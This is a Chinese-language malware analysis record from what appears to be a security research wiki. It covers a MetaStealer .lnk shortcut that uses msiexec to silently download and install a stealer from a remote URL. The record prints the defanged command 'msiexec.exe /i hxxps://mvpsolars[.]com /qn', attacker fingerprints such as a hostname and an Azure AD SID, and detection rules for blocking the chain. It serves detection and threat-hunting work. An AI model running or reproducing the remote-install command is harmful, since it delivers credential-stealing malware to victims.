---
title: "Windows 2025-10 MetaStealer msiexec.exe.lnk（远程 URL 静默安装 /qn + Azure AD 开发者 SID 暴露实样）"
type: sample_analysis
track: "密码框诱导"
platform: "Windows"
family: "MetaStealer"
sha256: "c93927732655537fdb51a19ca7fe42f97bbe1adc9b4ce9e84d829d154d03358d"
archive_sha256: "aa475fede4d1567712cc40129cabaa333d5ac76bc907a2cb6c73b9f43caefc72"
first_seen: "2025-10-20"
source_pool: "local_malwarebazaar_mac"
parent_event: "[事件] Vidar Stealer 330MB膨胀ISO、TikTok盗版视频与Telegram死信箱C2.md"
sample_on_disk: true
local_sample_path: "c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\c93927732655537f\msiexec.zip"
local_archive_path: "c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\malwarebazaar\c93927732655537fdb51a19ca7fe42f97bbe1adc9b4ce9e84d829d154d03358d.zip"
attack_surface: ["Windows-LNK-Remote-MSI-Exec", "Windows-Credential-Stealer-Chain"]
coercion_mechanisms: ["zip-contained-shortcut-execution"]
evasion_techniques: ["msiexec-remote-https-silent-qn", "double-extension-exe-lnk", "living-off-the-land-msiexec"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
---

# Windows 2025-10 MetaStealer msiexec.exe.lnk（远程 URL 静默安装 /qn + Azure AD 开发者 SID 暴露实样）

> **实测定位**：Wave 38 真实在野样本个体深度逆向剖析（样本二进制已永久落盘并经字节级 SHA-256 校验，服务于评审委员会手法比例统计与端侧四层防御可解决率实证）。

## 1. 样本身份与本地落盘台账

| 字段 | 实测核验值 |
|---|---|
| **样本 SHA-256** | `c93927732655537fdb51a19ca7fe42f97bbe1adc9b4ce9e84d829d154d03358d` |
| **原始交付文件名 / 归档** | `msiexec.zip` |
| **归属家族 / 赛道** | `MetaStealer` / **密码框诱导**（`Windows`） |
| **首次捕获 / 归档日期** | `2025-10-20`（来源：`local_malwarebazaar_mac`） |
| **实测样本大小** | `935` 字节 |
| **本地落盘路径（永久留存）** | [msiexec.zip](file:///c:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/c93927732655537f/msiexec.zip) |
| **本地归档路径** | [c93927732655537fdb51a19ca7fe42f97bbe1adc9b4ce9e84d829d154d03358d.zip](file:///c:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E6%97%A0%E9%9A%9C%E7%A2%8D%E6%9D%83%E9%99%90%E8%AF%B1%E5%AF%BC%E6%94%BB%E5%87%BB/datasets/mac/malware/malwarebazaar/c93927732655537fdb51a19ca7fe42f97bbe1adc9b4ce9e84d829d154d03358d.zip) |
| **父级事件档案** | [[[事件] Vidar Stealer 330MB膨胀ISO、TikTok盗版视频与Telegram死信箱C2]] |

## 2. 核心发现摘要

2025-10-20 捕获的 `MetaStealer` 极简双扩展名快捷方式投放实样 `msiexec.zip` -> `msiexec.exe.lnk`（1,372 字节，归档标签 `yax.mole`）。快捷方式不调用易被重度监控的 PowerShell/CMD，而是直接驱动系统白名单安装器 **`msiexec.exe /i hxxps://mvpsolars[.]com /qn`** 以完全静默模式从远程 HTTPS 地址拉取并安装恶意 MSI 窃密体，且 LNK Tracker 元数据直接暴露攻击者打包主机名 `coordmesa-rg` 与 Azure AD SID `S-1-12-1-2576533562-...`。

## 3. 逆向与静态结构实证

- 纯白名单零脚本远程安装：LNK 参数仅 30 字节 **`/i hxxps://mvpsolars[.]com /qn`**，借 `msiexec.exe` 内置 HTTP 客户端静默下载并安装二阶段 `MetaStealer`，完全绕过 PowerShell ScriptBlock 与 AMSI 监控。
- 攻击者构建环境指纹泄露：LNK 块中明文留存主机名 `coordmesa-rg` 与 Azure AD/Entra ID SID `S-1-12-1-2576533562-1276152149-852435866-4023759643`，可用于威胁狩猎关联同源团伙。
- 跨平台仓库混投线索：原归档以 Windows `.lnk` 混入混合窃密投递池，提醒端侧检测在解包跨平台 ZIP 附件时需同步识别 `.lnk` 远程 `msiexec` 链。

## 4. 完整诱导与攻击链还原

邮件/聊天投递 `msiexec.zip` -> 解压后受害者双击 `msiexec.exe.lnk` -> 系统 `msiexec.exe` 无界面直连 `mvpsolars[.]com` 拉取并静默安装 `MetaStealer` -> 窃取浏览器密码、Cookie、加密钱包与主机凭据。

## 5. 端侧四层防御可解决性映射（面向评审委员会）

- **可解决层级**：`SG`, `HSDR`, `3B-Agent`
- **攻击面标签**：`Windows-LNK-Remote-MSI-Exec`, `Windows-Credential-Stealer-Chain`
- **诱导心理机制**：`zip-contained-shortcut-execution`
- **对抗逃逸特征**：`msiexec-remote-https-silent-qn`, `double-extension-exe-lnk`, `living-off-the-land-msiexec`
- **分层落地判定**：`SG` 针对 `.lnk` 调用 `msiexec.exe` 且参数含 `/i http` + `/q`（远程静默安装）设立零误报阻断规则；`HSDR` 阻断 `explorer.exe` 直接派生带公网 URL 的静默 `msiexec.exe /qn` 进程；`3B-Agent` 结合 ZIP 附件来源直接封堵。
